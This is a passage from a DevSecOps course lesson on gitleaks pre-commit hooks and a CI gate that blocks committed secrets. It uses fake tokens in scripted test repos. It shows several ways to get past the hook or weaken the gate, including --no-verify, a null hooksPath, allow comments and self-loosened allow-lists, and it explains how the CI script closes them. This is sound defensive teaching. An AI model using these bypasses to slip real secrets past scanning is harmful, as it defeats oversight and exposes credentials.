  r.git('add', '-A', '-f');
  const hit = new Set(leaks(r.dir, ['git', '--pre-commit', '--staged']).map((f) =&gt; f.File));
  console.log(name.padEnd(40) + files.map(([, f]) =&gt; (hit.has(f) ? 'CHẶN' : 'lọt').padEnd(9)).join(''));
}</code></pre>
<pre><code class="language-bash">node chay/dso-2-2-pre-commit/03-ngoai-le.mjs</code></pre>
<div class="out">tệp bị chặn?                            (a)      (b)      (c)      (d)
0. không có ngoại lệ                    CHẶN     CHẶN     CHẶN     CHẶN
A. chỉ theo thư mục                     lọt      lọt      CHẶN     lọt
B. thư mục + giá trị, quên condition    lọt      lọt      lọt      CHẶN
C. thư mục VÀ giá trị (condition AND)   lọt      CHẶN     CHẶN     CHẶN</div>
<p>Option A silences the whole folder, so the real-looking token passes too. Option C is the only one that lets through just file (a). Option B looks almost like C and is missing one line.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — declaring both <code>paths</code> and <code>regexes</code> and assuming both must match.</strong> According to the README, with several criteria the default <code>condition</code> is <code>OR</code>: matching <em>one</em> is enough to be ignored. In row B the unknown password in <code>test/fixtures/</code> passes (path matches) and the fake password in <code>src/</code> passes too (value matches). Fix: write <code>condition = "AND"</code>, add <code>targetRules</code> (apply only to the named rules), and keep test cases for what <em>must</em> be blocked.</p></div>
<p>Two other ways to ignore appeared in lesson 1.3: a <code>gitleaks:allow</code> comment on the line, and a <code>.gitleaksignore</code> file listing <strong>fingerprints</strong> (the identifier of one finding; the README says this feature is experimental).</p>
<table><thead><tr><th>Method</th><th>Scope</th><th>Use it when</th></tr></thead><tbody>
<tr><td><code>gitleaks:allow</code></td><td>One line</td><td>An obvious example string the reviewer sees right in the diff.</td></tr>
<tr><td><code>.gitleaksignore</code></td><td>Exactly one finding</td><td>An old finding already handled, with the key revoked.</td></tr>
<tr><td><code>[[allowlists]]</code> + <code>AND</code></td><td>A narrow class of cases</td><td>Fake data repeated in many places. Put owner and review date in <code>description</code>.</td></tr>
<tr><td><code>disabledRules</code></td><td>A whole rule</td><td>Rarely. Needs agreement from whoever owns security.</td></tr></tbody></table>
<p>One more thing: the CI gate below runs with <code>--ignore-gitleaks-allow</code> and takes its config from the target branch. So a <code>gitleaks:allow</code> comment has <em>no</em> effect on the PR scan, while the hook and the scan on push to <code>main</code> (which lacks the flag) still honour it. A direct push to <code>main</code> carrying the comment gets past both. A new exception in <code>.gitleaks.toml</code> must be merged in its own PR before CI honours it. A team that wants it looser removes that flag and relies on reviewers.</p>
<p>gitleaks does not understand the “review date” in <code>description</code>: it is text for humans. Real expiry needs a person or a script to check it, like the exception file in lesson 1.3.</p>
<h3>--no-verify and the other ways around</h3>
<p>The Git documentation says it plainly: the <code>pre-commit</code> hook can be bypassed with <code>--no-verify</code>. It is not the only way. <code>04-vuot-hook.mjs</code> enables the hook and then tries to get a fake token in by several routes:</p>
<pre><code class="language-javascript">// Routes for a FAKE token into history despite "having a hook". Everything stays in tmp/.
import fs from 'node:fs';
import path from 'node:path';
import { here, repo, run, fakeToken } from './lib.mjs';

const r = repo('dso22-bypass');
const hook = path.join(r.dir, '.githooks/pre-commit');
r.write('.githooks/pre-commit', fs.readFileSync(path.join(here, 'pre-commit'), 'utf8'));
fs.chmodSync(hook, 0o755);
r.commit('chore: init');
const base = r.head();
r.git('config', 'core.hooksPath', '.githooks');

let n = 0;
const token = (suffix = '') =&gt; { n++; r.write(&#96;leak&#36;{n}.js&#96;, &#96;const t = '&#36;{fakeToken()}';&#36;{suffix}&#92;n&#96;); r.git('add', '-A'); };
const report = (label, result) =&gt; console.log(&#96;&#36;{label.padEnd(46)} &#36;{result.status === 0 ? 'COMMIT ĐƯỢC TẠO' : 'bị chặn'}&#96;);
const reset = () =&gt; { r.git('reset', '-q', '--hard'); };

token(); report('0. git commit bình thường', r.git('commit', '-qm', 'x')); reset();
token(); report('1. git commit --no-verify', r.git('commit', '-qm', 'x', '--no-verify'));
token(); report('2. git -c core.hooksPath=/dev/null commit', r.git('-c', 'core.hooksPath=/dev/null', 'commit', '-qm', 'x'));
fs.chmodSync(hook, 0o644);
token(); report('3. tệp hook mất quyền chạy (chmod -x)', r.git('commit', '-qm', 'x', '--', &#96;leak&#36;{n}.js&#96;));
fs.chmodSync(hook, 0o755); r.git('checkout', '-q', '--', '.githooks');
token(' // gitleaks:allow'); report('4. thêm chú thích gitleaks:allow', r.git('commit', '-qm', 'x'));

const clone = path.resolve('tmp/dso22-bypass-clone');
fs.rmSync(clone, { recursive: true, force: true });
run('.', 'git', 'clone', '-q', r.dir, clone);
fs.writeFileSync(path.join(clone, 'new.js'), &#96;const t = '&#36;{fakeToken()}';&#92;n&#96;);
run(clone, 'git', 'add', '-A');
report('5. bản clone mới, chưa đặt core.hooksPath', run(clone, 'git', 'commit', '-qm', 'x'));

r.git('switch', '-qc', 'side', base);
token(); r.git('commit', '-qm', 'x', '--no-verify');
r.git('switch', '-q', 'main');
report('6. git merge một nhánh đã chứa token', r.git('merge', '-q', '--no-ff', '-m', 'merge side', 'side'));
console.log('7. sửa tệp ngay trên web của GitHub/GitLab    (hook ở máy bạn không chạy — không mô phỏng)');</code></pre>
<pre><code class="language-bash">node chay/dso-2-2-pre-commit/04-vuot-hook.mjs</code></pre>
<div class="out">0. git commit bình thường                      bị chặn
1. git commit --no-verify                      COMMIT ĐƯỢC TẠO
2. git -c core.hooksPath=/dev/null commit      COMMIT ĐƯỢC TẠO
3. tệp hook mất quyền chạy (chmod -x)          COMMIT ĐƯỢC TẠO
4. thêm chú thích gitleaks:allow               COMMIT ĐƯỢC TẠO
5. bản clone mới, chưa đặt core.hooksPath      COMMIT ĐƯỢC TẠO
6. git merge một nhánh đã chứa token           COMMIT ĐƯỢC TẠO
7. sửa tệp ngay trên web của GitHub/GitLab    (hook ở máy bạn không chạy — không mô phỏng)</div>
<p>Most need no bad intent. Cases 3 and 5 are everyday life: a newcomer clones and forgets the setting, or the file loses its executable bit when copied to another machine (Git then only prints a hint and carries on). Case 6: <code>git merge</code> does not call <code>pre-commit</code>; Git has a separate <code>pre-merge-commit</code> hook, not installed here.</p>
<p>One more way around sits in the configuration and needs no command at all: files matching the default path allow-list (<code>package-lock.json</code>, <code>node_modules/</code>…, see “Your own rule”) pass both the hook and CI.</p>
<p>Do not try to “lock” <code>--no-verify</code> with tricks. The machine belongs to the developer, who can change anything on it. A hook must be fast and rarely wrong so people <em>want</em> to keep it; the mandatory part goes where they cannot change it alone.</p>
<h3>The CI gate: scan the right commits, distrust the PR’s own config</h3>
<p>A <strong>PR</strong> (<em>pull request</em>, a request to merge a branch) has a <strong>target branch</strong> (base) and the new branch tip (head). The CI gate has four jobs, each closing one way around:</p>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Scan every commit from base to head</div><div class="lz-nsub">A token added then removed is still in history.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Take config and ignore list from base</div><div class="lz-nsub">A PR must not write its own marking scheme.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Inspect changes made inside merge commits</div><div class="lz-nsub"><code>git log</code> shows no diff for merge commits by default.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Missing commits mean failure</div><div class="lz-nsub">Lesson 1.2 showed it: a wrong ref makes gitleaks scan 0 commits and still exit 0.</div></div></div></div>
<p>The script <code>ci-scan.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# CI gate: scan exactly the PR commits, with the TARGET BRANCH config.
# Usage: ci-scan.sh BASE_SHA HEAD_SHA   (exit 0 clean, 7 secret found, other = broken)
set -euo pipefail
base=&#36;{1:?missing base sha}
head=&#36;{2:?missing head sha}

for sha in "$base" "$head"; do
  if ! git rev-parse --verify --quiet "$sha^{commit}" &gt;/dev/null; then
    echo "ci-scan: commit $sha is not in this clone (shallow checkout?)" &gt;&amp;2
    exit 2
  fi
done

work=$(mktemp -d)
trap 'rm -rf "$work"' EXIT
# A clone with NO checkout: no PR .gitleaksignore or config on disk
git clone --quiet --no-checkout . "$work/repo"
git show "$base:.gitleaks.toml" &gt; "$work/gitleaks.toml"
# The ignore list also comes from the target branch (if any)
if git cat-file -e "$base:.gitleaksignore" 2&gt;/dev/null; then
  git show "$base:.gitleaksignore" &gt; "$work/.gitleaksignore"
fi

gitleaks git --config "$work/gitleaks.toml" --ignore-gitleaks-allow &#92;
  --gitleaks-ignore-path "$work" &#92;
  --log-opts="--diff-merges=first-parent $base..$head" &#92;
  --redact --verbose --no-banner --no-color --exit-code 7 "$work/repo"</code></pre>
<p><code>05-ci.mjs</code> builds six PRs and grades each with four kinds of gate:</p>
<pre><code class="language-javascript">// Compare CI gates on the same PRs. git, gitleaks and ci-scan.sh all run FOR REAL.
import fs from 'node:fs';
import path from 'node:path';
import { here, repo, run, fakeToken } from './lib.mjs';

const script = path.join(here, 'ci-scan.sh');
const config = fs.readFileSync(path.join(here, 'gitleaks.toml'), 'utf8');
const secretLine = () =&gt; &#96;const t = '&#36;{fakeToken()}';&#92;n&#96;;

const prs = {
  'PR sạch': (r) =&gt; { r.write('src/a.js', 'export const room = "LAB-201";&#92;n'); r.commit('a'); },
  'thêm token rồi xoá ở commit sau': (r) =&gt; {
    r.write('src/a.js', secretLine()); r.commit('a');
    r.write('src/a.js', 'export {};&#92;n'); r.commit('b');
  },
  'token + tự nới .gitleaks.toml': (r) =&gt; {
    r.write('src/a.js', secretLine());
    r.write('.gitleaks.toml', config + "&#92;n[[allowlists]]&#92;npaths = ['''^src/''']&#92;n"); r.commit('a');
  },
  'token + chú thích gitleaks:allow': (r) =&gt; { r.write('src/a.js', secretLine().trim() + ' // gitleaks:allow&#92;n'); r.commit('a'); },
  'token + thêm .gitleaksignore': (r) =&gt; {
    r.write('src/a.js', secretLine()); r.commit('a');
    r.write('.gitleaksignore', &#96;&#36;{r.head()}:src/a.js:github-pat:1&#92;n&#96;); r.commit('b');
  },
  'token nhét vào chính commit merge': (r) =&gt; {
    r.git('switch', '-qc', 'side'); r.write('side.txt', 's&#92;n'); r.commit('s');
    r.git('switch', '-q', 'feat'); r.write('feat.txt', 'f&#92;n'); r.commit('f');
    r.git('merge', '-q', '--no-ff', '--no-commit', 'side');
    r.write('src/a.js', secretLine()); r.commit('merge side');
  },
};

const word = (code) =&gt; (code === 0 ? 'xanh' : code === 7 || code === 1 ? 'ĐỎ' : &#96;hỏng(&#36;{code})&#96;);
console.log('PR'.padEnd(36) + 'pre-commit entry'.padEnd(19) + 'gitleaks dir'.padEnd(15) + 'git base..head'.padEnd(17) + 'ci-scan.sh');
let last;
for (const [name, build] of Object.entries(prs)) {
  const r = repo('dso22-ci');
  r.write('.gitleaks.toml', config); r.write('README.md', 'LabFlow&#92;n'); r.commit('init');
  const base = r.head();
  r.git('switch', '-qc', 'feat');
  build(r);
  const head = r.head();
  const gl = (...a) =&gt; run(r.dir, 'gitleaks', ...a, '--redact', '--no-banner', '--log-level', 'error').status;
  const hookEntry = gl('git', '--pre-commit', '--staged'); // the hook command, run on CI's clean checkout
  const dirScan = gl('dir', '.');
  const range = gl('git', &#96;--log-opts=&#36;{base}..&#36;{head}&#96;);
  const ci = run(r.dir, 'bash', script, base, head).status;
  console.log(name.padEnd(36) + word(hookEntry).padEnd(19) + word(dirScan).padEnd(15) + word(range).padEnd(17) + word(ci));
  if (name === 'PR sạch') last = { dir: r.dir, base, head };
}

// Shallow checkout (1 commit): the target branch commit is missing
const shallow = path.resolve('tmp/dso22-shallow');
fs.rmSync(shallow, { recursive: true, force: true });
run('.', 'git', 'clone', '-q', '--depth', '1', &#96;file://&#36;{last.dir}&#96;, shallow);
const s = run(shallow, 'bash', script, last.base, last.head);
console.log(&#96;&#92;ncheckout nông (--depth 1): exit &#36;{s.status}&#96;);
console.log(s.stderr.trim().replace(/[0-9a-f]{40}/, (x) =&gt; x.slice(0, 7) + '…'));</code></pre>
<pre><code class="language-bash">chmod +x chay/dso-2-2-pre-commit/ci-scan.sh
node chay/dso-2-2-pre-commit/05-ci.mjs</code></pre>
<div class="out">PR                                  pre-commit entry   gitleaks dir   git base..head   ci-scan.sh
PR sạch                             xanh               xanh           xanh             xanh
thêm token rồi xoá ở commit sau     xanh               xanh           ĐỎ               ĐỎ
token + tự nới .gitleaks.toml       xanh               xanh           xanh             ĐỎ
token + chú thích gitleaks:allow    xanh               xanh           xanh             ĐỎ
token + thêm .gitleaksignore        xanh               ĐỎ             xanh             ĐỎ
token nhét vào chính commit merge   xanh               ĐỎ             xanh             ĐỎ

checkout nông (--depth 1): exit 2
ci-scan: commit af2a6fe… is not in this clone (shallow checkout?)</div>
<p>Read by column. “pre-commit entry” (the hook command run in CI) is green all six times: useless. <code>gitleaks dir</code> sees only files that exist now. A naive <code>git base..head</code> is beaten four ways. <code>ci-scan.sh</code> is green on exactly one row: the clean PR. The last lines are a shallow checkout (only the newest commit downloaded): the script exits 2 instead of pretending to be clean.</p>
<div class="callout warn"><p>A limit of <code>--diff-merges=first-parent</code>: if your branch has just merged <code>main</code> into itself, that merge commit’s diff includes what is new on <code>main</code>, so a finding that belongs to <code>main</code> may reappear on the PR. Check the path and commit before blaming the PR author.</p></div>
<p>A GitHub Actions workflow (the file describing the pipeline) calls the script. It downloads one exact gitleaks version and checks the <strong>checksum</strong> (hash of the downloaded file) before running it:</p>
<pre><code class="language-yaml">name: secret-scan
on:
  pull_request:
  push:
    branches: [main]
permissions:
  contents: read
jobs:
  gitleaks:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          fetch-depth: 0 # enough history to include the target branch commit
          persist-credentials: false
      - name: Install gitleaks with a pinned checksum
        env:
          VERSION: '8.30.1'
          SHA256: '551f6fc83ea457d62a0d98237cbad105af8d557003051f41f3e7ca7b3f2470eb'
        run: |
          cd "$RUNNER_TEMP"
          file="gitleaks_&#36;{VERSION}_linux_x64.tar.gz"
          curl -sSfLO "https://github.com/gitleaks/gitleaks/releases/download/v&#36;{VERSION}/&#36;{file}"
          echo "&#36;{SHA256}  &#36;{file}" | sha256sum -c -
          tar -xzf "$file" gitleaks
          echo "$RUNNER_TEMP" &gt;&gt; "$GITHUB_PATH"
      - name: Scan the commits of this pull request
        if: github.event_name == 'pull_request'
        env:
          BASE_SHA: &#36;{{ github.event.pull_request.base.sha }}
          HEAD_SHA: &#36;{{ github.event.pull_request.head.sha }}
        run: ./scripts/ci-scan.sh "$BASE_SHA" "$HEAD_SHA"
      - name: Scan the whole history of main
        if: github.event_name == 'push'
        run: gitleaks git --log-opts="--all --full-history --diff-merges=first-parent" --redact --no-banner .</code></pre>
<p>In a real repo: this file goes into <code>.github/workflows/</code>, the script into <code>scripts/ci-scan.sh</code> (executable), and <code>.gitleaks.toml</code> must already be on the target branch. The very first PR adding the config will be red because the target branch lacks it; merge the config on its own first. Finally, check the syntax of everything with <code>07-kiem.mjs</code>:</p>
<pre><code class="language-javascript">// Syntax check: shellcheck for two scripts, actionlint for the workflow, js-yaml for two YAML files.
import fs from 'node:fs';
import path from 'node:path';
import yaml from 'js-yaml';
import { here, run } from './lib.mjs';

for (const [cmd, ...args] of [['shellcheck', 'pre-commit'], ['shellcheck', 'ci-scan.sh'], ['actionlint', '-no-color', 'secret-scan.yml']]) {
  const r = run(here, cmd, ...args);
  console.log(&#96;$ &#36;{[cmd, ...args].join(' ')}  → exit &#36;{r.status}&#96;);
  if (r.stdout) console.log(r.stdout.trim());
}
for (const f of ['pre-commit-config.yaml', 'secret-scan.yml']) {
  const doc = yaml.load(fs.readFileSync(path.join(here, f), 'utf8'));
  console.log(&#96;js-yaml đọc &#36;{f}: &#36;{Object.keys(doc).join(', ')}&#96;);
}</code></pre>
<pre><code class="language-bash">node chay/dso-2-2-pre-commit/07-kiem.mjs</code></pre>
<div class="out">$ shellcheck pre-commit  → exit 0
$ shellcheck ci-scan.sh  → exit 0
$ actionlint -no-color secret-scan.yml  → exit 0
js-yaml đọc pre-commit-config.yaml: minimum_pre_commit_version, repos
js-yaml đọc secret-scan.yml: name, on, permissions, jobs</div>
<p>The last step runs on a push to <code>main</code> and scans the whole history. The command is longer than <code>gitleaks git .</code> for a reason: gitleaks reads history through <code>git log</code>, and <code>git log</code> prints no diff for merge commits by default. A token that exists only in a merge commit makes <code>gitleaks git .</code> exit 0. The three options inside <code>--log-opts</code>:</p>
<table><thead><tr><th>Option</th><th>Meaning</th></tr></thead><tbody>
<tr><td><code>--all</code></td><td>Start from every ref (branch, tag…) present in the clone, not only the current branch.</td></tr>
<tr><td><code>--full-history</code></td><td>Do not let Git simplify parts of history away.</td></tr>
<tr><td><code>--diff-merges=first-parent</code></td><td>For a merge commit, print the difference from the first parent (the branch receiving the merge).</td></tr></tbody></table>
<p>The price: a token added on a branch and then merged with a merge commit is reported <strong>twice</strong> (at the original commit and at the merge). A baseline or <code>.gitleaksignore</code> has to list both. And because of <code>--all</code>, a secret on an unmerged branch that the job fetched also turns this step red. A repo with old debt turns red immediately; handle it with an owned baseline as in lesson 1.3 rather than switching the step off.</p>
<h4>Misleading greens: run them yourself</h4>
<p><code>09-pham-vi.mjs</code> checks four things: the hook command with an empty staging area, a token in a merge commit, how many times one is reported, and the default skipped paths. Code 0 = nothing found, 7 = found.</p>
<pre><code class="language-javascript">// Misleading greens. git, gitleaks and ci-scan.sh all run FOR REAL, in temp repos.
import fs from 'node:fs';
import path from 'node:path';
import { here, repo, run, fakeToken, dbUrl, rand, leaks } from './lib.mjs';

const config = fs.readFileSync(path.join(here, 'gitleaks.toml'), 'utf8');
const gl = (r, ...a) =&gt; run(r.dir, 'gitleaks', ...a, '--redact', '--no-banner', '--log-level', 'error', '--exit-code', '7').status;
const show = (label, code) =&gt; console.log(&#96;&#36;{label.padEnd(62)} exit &#36;{code}&#96;);
const start = (name) =&gt; {
  const r = repo(name);
  r.write('.gitleaks.toml', config); r.write('README.md', 'LabFlow&#92;n'); r.commit('init');
  return r;
};
const secretLine = () =&gt; &#96;const t = '&#36;{fakeToken()}';&#92;n&#96;;

console.log('1) token ĐÃ commit, khu chờ rỗng');
const a = start('dso22-scope-a');
a.write('src/a.js', secretLine()); a.commit('a');
show('lệnh của hook gitleaks (git --pre-commit --staged)', gl(a, 'git', '--pre-commit', '--staged'));
show('gitleaks dir .', gl(a, 'dir', '.'));
show('gitleaks git .', gl(a, 'git', '.'));

console.log('&#92;n2) token chỉ nằm trong commit merge, rồi bị xoá');
const m = start('dso22-scope-m');
m.git('switch', '-qc', 'side'); m.write('side.txt', 's&#92;n'); m.commit('s');
m.git('switch', '-q', 'main'); m.write('main.txt', 'm&#92;n'); m.commit('m');
m.git('merge', '-q', '--no-ff', '--no-commit', 'side');
m.write('src/a.js', secretLine()); m.commit('merge side');
m.write('src/a.js', 'export {};&#92;n'); m.commit('remove');
show('gitleaks git .', gl(m, 'git', '.'));
show('gitleaks git --log-opts="… --diff-merges=first-parent" .', gl(m, 'git', '--log-opts=--all --full-history --diff-merges=first-parent', '.'));


console.log('&#92;n3) token thêm trên nhánh, gộp bằng --no-ff: mỗi lệnh báo mấy phát hiện?');
const d = start('dso22-scope-d');
d.git('switch', '-qc', 'side'); d.write('src/a.js', secretLine()); d.commit('a');
d.git('switch', '-q', 'main'); d.git('merge', '-q', '--no-ff', '-m', 'merge side', 'side');
console.log(&#96;gitleaks git .: &#36;{leaks(d.dir, ['git', '.']).length}&#96;);
console.log(&#96;thêm --diff-merges=first-parent: &#36;{leaks(d.dir, ['git', '--log-opts=--all --full-history --diff-merges=first-parent', '.']).length}&#96;);

console.log('&#92;n4) cổng CI với [extend] useDefault = true');
for (const [file, text] of [
  ['src/a.js', secretLine()],
  ['package-lock.json', &#96;{ "token": "&#36;{fakeToken()}" }&#92;n&#96;],
  ['node_modules/x/a.js', secretLine()],
  ['node_modules/x/db.env', dbUrl(rand(16))],
  ['.gitleaks.toml', &#96;&#36;{config}&#92;n# &#36;{secretLine()}&#96;],
]) {
  const r = start('dso22-scope-p');
  const base = r.head();
  r.write(file, text); r.git('add', '-f', file); r.git('commit', '-qm', 'a');
  show(&#96;ci-scan.sh, bí mật giả trong &#36;{file}&#96;, run(r.dir, 'bash', path.join(here, 'ci-scan.sh'), base, r.head()).status);
}</code></pre>
<pre><code class="language-bash">node chay/dso-2-2-pre-commit/09-pham-vi.mjs</code></pre>
<div class="out">1) token ĐÃ commit, khu chờ rỗng
lệnh của hook gitleaks (git --pre-commit --staged)             exit 0
gitleaks dir .                                                 exit 7
gitleaks git .                                                 exit 7

2) token chỉ nằm trong commit merge, rồi bị xoá
gitleaks git .                                                 exit 0
gitleaks git --log-opts="… --diff-merges=first-parent" .       exit 7

3) token thêm trên nhánh, gộp bằng --no-ff: mỗi lệnh báo mấy phát hiện?
gitleaks git .: 1
thêm --diff-merges=first-parent: 2

4) cổng CI với [extend] useDefault = true
ci-scan.sh, bí mật giả trong src/a.js                          exit 7
ci-scan.sh, bí mật giả trong package-lock.json                 exit 0
ci-scan.sh, bí mật giả trong node_modules/x/a.js               exit 0
ci-scan.sh, bí mật giả trong node_modules/x/db.env             exit 0
ci-scan.sh, bí mật giả trong .gitleaks.toml                    exit 0</div>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine runs no GitHub jobs) — on your own test repo you should see:</strong> a PR containing a fake token turns the <code>gitleaks</code> job red at the scan step; a clean PR is green. actionlint only proves the syntax. <strong>Done when</strong> you see both colours.</p></div>
<p>One hole the script cannot patch by itself: the workflow and <code>ci-scan.sh</code> are also in the PR, so its author can edit them. The blocking part must live in repo settings: make this job a <strong>required check</strong> (must pass before merging), and require owner review for changes to <code>.github/</code>, <code>scripts/</code>, <code>.gitleaks.toml</code> and <code>.gitleaksignore</code> through a <strong>CODEOWNERS</strong> file (who owns which path). Setting up required checks: <a href="/courses/github-actions/learn?lessonSlug=ga-14-1-cong-chat-luong">GitHub Actions 14.1</a>.</p>
<h3>A real incident: Codecov 2021, a downloaded script was altered</h3>
<p><strong>Codecov</strong> is a test coverage service. Many CI pipelines downloaded its <strong>Bash Uploader</strong> script and ran it. According to <a href="https://about.codecov.io/security-update/" target="_blank" rel="noopener">Codecov’s official security notice</a> (April 2021), the script had been modified to send CI environment variables, secrets included, to the outside. Customers had to <strong>rotate</strong> (revoke the old value and issue a new one) all their CI secrets.</p>
<p>Analogy: you let a repairer in because you trust the company name, but the person who shows up carries a device that copies your keys.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Script altered</span><span class="lz-d">Same download address, different content.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">CI downloads and runs it</span><span class="lz-d">The script can read the job’s environment variables.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Secrets sent out</span><span class="lz-d">No commit contains them, so scanning the repo shows nothing.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Rotate everything</span><span class="lz-d">Exposed means revoke; do not wait to see whether anyone used it.</span></div></div>
<p>Two lessons for your pipeline:</p>
<ul>
<li><strong>Anything fetched from the internet into CI is supply chain.</strong> That is why <code>secret-scan.yml</code> pins one gitleaks version and records its SHA256 <em>in the repo</em>, then runs <code>sha256sum -c</code> before unpacking. If the file on the server is swapped, the hash does not match, the step stops and the file never runs. Limit: a checksum proves “the file I pinned”, not that the file is harmless.</li>
<li><strong>Exposed means revoke.</strong> The same principle as a CI run that is red because of a secret: deleting the code line or the log does not call back a value that already left (<a href="/courses/devsecops/learn?lessonSlug=dso-2-5-lo-roi">lesson 2.5</a>).</li></ul>
<h3>Speed: a slow hook is a skipped hook</h3>
<p>The right question is what the hook’s time grows with. <code>06-toc-do.mjs</code> times five kinds of scan, then tries one “speed-up” flag:</p>
<pre><code class="language-javascript">// REAL timings of the hook and other scans. Median of 5 runs.
import { repo, run, rand } from './lib.mjs';

const median = (dir, args) =&gt; {
  const times = [];
  for (let i = 0; i &lt; 5; i++) {
    const t = performance.now();
    const r = run(dir, 'gitleaks', ...args, '--no-banner', '--log-level', 'error');
    if (r.status !== 0) throw new Error(&#96;exit &#36;{r.status}: &#36;{r.stderr}&#96;);
    times.push(performance.now() - t);
  }
  return &#96;&#36;{(times.sort((a, b) =&gt; a - b)[2] / 1000).toFixed(2)} s&#96;;
};
const code = (lines) =&gt; Array.from({ length: lines }, (_, i) =&gt; &#96;export const room_&#36;{i} = 'LAB-&#36;{i % 997}';&#96;).join('&#92;n') + '&#92;n';

const r = repo('dso22-speed');
r.write('.gitignore', 'dist/&#92;n');
for (let i = 0; i &lt; 200; i++) r.write(&#96;src/f&#36;{i}.js&#96;, code(100));
r.commit('200 files');
for (let i = 0; i &lt; 3000; i++) r.write(&#96;dist/chunk&#36;{i % 100}/f&#36;{i}.js&#96;, code(100));

const staged = ['git', '--pre-commit', '--staged'];
console.log('lượt quét                                      trung vị');
r.write('src/f1.js', code(101)); r.git('add', 'src/f1.js');
console.log(&#96;hook: thêm 1 dòng                              &#36;{median(r.dir, staged)}&#96;);
r.write('data/seed.js', code(100000)); r.git('add', 'data/seed.js');
console.log(&#96;hook: thêm tệp seed 100000 dòng                &#36;{median(r.dir, staged)}&#96;);
r.git('rm', '-qf', '--cached', 'data/seed.js');
console.log(&#96;hook: bỏ tệp seed khỏi phần đã add             &#36;{median(r.dir, staged)}&#96;);
console.log(&#96;gitleaks dir . (đọc CẢ dist/ đã ignore)        &#36;{median(r.dir, ['dir', '.'])}&#96;);
console.log(&#96;gitleaks git . (lịch sử)                       &#36;{median(r.dir, ['git', '.'])}&#96;);

// The price of --max-target-megabytes: faster because large files are SKIPPED
const big = repo('dso22-big');
big.write('a.txt', 'a&#92;n'); big.commit('init');
big.write('dump.sql', &#96;-- token &#36;{'gh' + 'p_' + rand(36)}&#92;n&#96; + code(60000));
big.git('add', '-A');
const count = (...extra) =&gt; run(big.dir, 'gitleaks', ...staged, ...extra, '--no-banner', '--log-level', 'error').status;
console.log(&#96;&#92;ntệp &#36;{(code(60000).length / 1e6).toFixed(1)} MB có token, hook mặc định:       exit &#36;{count()}&#96;);
console.log(&#96;cùng tệp, thêm --max-target-megabytes 1:       exit &#36;{count('--max-target-megabytes', '1')}&#96;);</code></pre>
<pre><code class="language-bash">node chay/dso-2-2-pre-commit/06-toc-do.mjs</code></pre>
<div class="out">lượt quét                                      trung vị
hook: thêm 1 dòng                              0.04 s
hook: thêm tệp seed 100000 dòng                0.66 s
hook: bỏ tệp seed khỏi phần đã add             0.04 s
gitleaks dir . (đọc CẢ dist/ đã ignore)        1.12 s
gitleaks git . (lịch sử)                       0.07 s

tệp 2.2 MB có token, hook mặc định:       exit 1
cùng tệp, thêm --max-target-megabytes 1:       exit 0</div>
<p>This is one run on the authoring machine (macOS arm64); yours will differ. What matters is how the rows relate:</p>
<ul>
<li>The hook grows with <strong>how much you are committing</strong>. One added line is near instant, a large data file is clearly slower.</li>
<li><code>gitleaks dir .</code> reads the <code>dist/</code> folder (build output) even though Git ignores it. Do not put it in a hook. <code>node_modules</code>, however, is skipped by the default allow-list, so do not assume this command inspected it.</li>
<li>History scanning grows with the number of commits; this test repo has one, so it is quick. Measurements on a 20000-commit repo are in <a href="/courses/devsecops/learn?lessonSlug=dso-1-2-ban-do">lesson 1.2</a>.</li>
<li><code>--max-target-megabytes 1</code> skips the large file, and the token in it goes with it: the exit code goes from 1 (leak) to 0.</li></ul>
<p>When a hook is slow, fix it in this order: stop committing generated and large data files; move heavy work (history scans, tests) to CI; only then consider skipping paths, with a written reason.</p>
<h3>When the hook rings</h3>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Read RuleID, File, Line</span><span class="lz-d">Do not paste the value into a chat to ask about it.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Real or noise?</span><span class="lz-d">Can this value open anything?</span></div>
<div class="lz-step"><span class="lz-k">3a · real</span><span class="lz-t">Move it out of the code</span><span class="lz-d">Use an environment variable and <code>git add</code> again. If it was ever pushed, revoke it.</span></div>
<div class="lz-step"><span class="lz-k">3b · noise</span><span class="lz-t">Narrow exception</span><span class="lz-d">Add a test case, change the allow-list in its own PR, get it reviewed.</span></div></div>
<h3>How companies do it</h3>
<p>In the first week on a project, a DevOps intern often gets a task like: “this repo does not block secrets yet, try setting it up”. An order that causes few surprises:</p>
<ul>
<li>Scan the whole history first (with the full-flag command from “The CI gate”) and report <em>privately</em> to your mentor. Do not paste results into a shared channel or try any key you find.</li>
<li>Turn on CI so it blocks only the PR’s new commits; record old debt in a baseline with a named owner (lesson 1.3).</li>
<li>Add the developer hook afterwards, with one setup line in the README and in the project bootstrap script.</li>
<li>Write down what happens on a false alarm: who approves exceptions and how fast they answer.</li></ul>
<p>In a serious team a <strong>security champion</strong> (the team’s security contact) looks after <code>.gitleaks.toml</code>, CI uses the pinned tool version, and the red/green runs are kept as evidence for the client’s security checklist. With a client on Jenkins, GitLab CI or Azure Pipelines, <code>ci-scan.sh</code> stays as is; only the way you obtain the base and head commit IDs changes (<a href="/courses/devsecops/learn?lessonSlug=dso-8-8-jenkins-gitlab-azure">lesson 8.8</a>).</p>
<p><strong>About the tool:</strong> the gitleaks README (read on 8 December 2026) says the project is feature complete, future releases are security patches only, and the author has moved to Betterleaks. 8.30.1 is still fine for learning. Your part is the script, the test cases and the process, so changing scanners later means re-running the cases to see whether they still hold.</p>
<h3>cuongthai.com: how much is enough</h3>
